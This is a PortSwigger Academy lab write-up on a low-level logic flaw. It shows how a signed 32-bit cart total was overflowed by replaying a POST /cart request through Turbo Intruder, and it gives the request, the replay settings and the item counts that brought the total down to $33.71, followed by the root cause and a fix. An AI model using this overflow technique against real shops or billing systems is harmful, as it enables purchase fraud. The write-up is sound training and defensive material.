# Lab 05 — Low-level logic flaw

![Status: Solved](../../assets/badges/Status-Solved.svg)
![Platform: PortSwigger Academy](../../assets/badges/Platform-PortSwigger_Academy.svg)
![Category: Business Logic](../../assets/badges/Category-business-logic.svg)
![Difficulty: Practitioner](../../assets/badges/Difficulty-Practitioner.svg)

[Italiano](../../business-logic/05-low-level-logic-flaw.md) · **English** · [Module index](README.md) · [Main index](../../README.en.md) · [Cheatsheet](../cheatsheets/)

| Field | Detail |
| :--- | :--- |
| **Status** | Solved |
| **Difficulty** | Practitioner |
| **Time spent** | **10 min** |
| **Session note** | Signed `int32` integer overflow on cart total via Turbo Intruder |
| **Tool** | Burp Suite (Repeater, Turbo Intruder) |
| **Class** | Integer Overflow / Low-Level Logic Flaw (CWE-190, CWE-840) |

## Summary

`POST /cart` accepted at most 99 items per request (`quantity=99`, above
that it said `Quantity invalid`), but nothing stopped you from repeating it.
The total in cents was a **signed 32-bit integer (`int32`)**: by repeating
`POST /cart` with Turbo Intruder it went over $2^{31}-1$ and started again
from the negatives. From there I brought it to `$33.71`, under the `$100.00`
of credit.

## Mechanism & Attack

- **Observation:** when I raised `quantity` I got the error (`quantity invalid`). So there
  was a limit on the single request (`99`), but not on the cart total.
- **Setup:** I sent `POST /cart` with `productId=1&quantity=99&redir=CART` to Turbo
  Intruder, one request at a time (`concurrentConnections=1`,
  `requestsPerConnection=100`, `engine=Engine.BURP2`) and in blocks (e.g.
  `COUNT = 20`), until it went over the `int32` limit (`2,147,483,647`
  cents). I brought the total back to just under zero and went up again with
  a cheaper product (`Cheshire Cat Grin`, `$96.59`).

~~~text
POST /cart HTTP/2
Host: <lab-id>.web-security-academy.net
Cookie: session=<session-cookie>
Content-Type: application/x-www-form-urlencoded
Content-Length: 34

productId=1&quantity=99&redir=CART

# Turbo Intruder setup (no %s marker, serial replay):
#   concurrentConnections=1, requestsPerConnection=100, pipeline=False
#   engine=Engine.BURP2, COUNT=20 (run in batches; all 302 Found -> /cart)
# Final cart (32,136 items):
#   32123x Lightweight "l33t" Leather Jacket ($1337.00)
#          = 4,294,845,100 cents (int32 wrap mod 2^32 -> -$1221.96)
#      13x Cheshire Cat Grin ($96.59)
#          =       125,567 cents (+$1255.67)
# Total: $33.71 | Store credit: $100.00 (-> $66.29 after Place order)
~~~

- **Note:** **10 min** for the first Practitioner of the module. `32,123` jackets are
  `324 × 99 + 47`. With the `13` *Cheshire Cat Grin* the real total is
  `4,294,970,667` cents (`4,294,970,667 - 2^32 = 3,371`, so `$33.71`).

## Root Cause & Fix

- **Cause:** the total was a signed 32-bit integer, with no overflow checks and no cap
  on the quantity in the whole cart.
- **Fix:** use a type made for money (`BigDecimal` / `NUMERIC`), check for overflow
  on sums and multiplications (`Math.addExact` / `multiplyExact`), cap the
  items in the cart and reject totals that are negative or too low at
  checkout.

## B2B SaaS Takeaway

> [!IMPORTANT]
> With billing, API quotas, seats or prepaid credits I always try **repeated
> accumulation**, even if the single request has a limit (`max=99`): that
> limit doesn't protect the total or an `int32` counter.
